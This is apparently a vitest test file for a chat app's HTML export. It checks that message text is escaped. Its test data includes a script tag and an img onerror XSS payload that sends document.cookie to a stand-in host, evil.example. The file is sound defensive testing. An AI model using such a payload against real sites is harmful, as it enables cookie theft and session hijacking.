import { describe, expect, it, vi } from 'vitest';
import type { Message, Topic } from '../store/types';

// The export tool uses i18n's t()/locale()/formatDateTime — stubbed for node so only escaping logic is tested
vi.mock('../i18n', () => ({
  t: (key: string) => key,
  locale: () => 'zh-CN',
  formatDateTime: () => '2026-01-01 00:00',
}));

const { exportAsHtml } = await import('./exportConversation');

function msg(role: 'user' | 'assistant', content: string): Message {
  return { role, content, timestamp: Date.now() } as unknown as Message;
}

function topic(history: Message[]): Topic {
  return { id: 't1', name: '测试话题', summary: '', history, renamed: false } as unknown as Topic;
}

describe('exportAsHtml escaping (CHAT-1)', () => {
  it('escapes HTML/script payloads in plain message text', () => {
    const html = exportAsHtml(
      topic([
        msg('user', '看看这个 <script>alert(1)</script>'),
        msg(
          'assistant',
          '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)"> 好的',
        ),
      ]),
      { includeReasoning: false },
    );
    // No raw markup from any plain text (user and assistant alike) may reach the output
    expect(html).not.toContain('<script>');
    expect(html).not.toContain('<img ');
    // Escaped entities are present
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('&lt;img');
  });

  it('still renders basic markdown markup after whole-input escaping', () => {
    const html = exportAsHtml(topic([msg('assistant', '**要点** 与 `code`')]), {
      includeReasoning: false,
    });
    expect(html).toContain('<strong>要点</strong>');
    expect(html).toContain('<code>code</code>');
  });
});
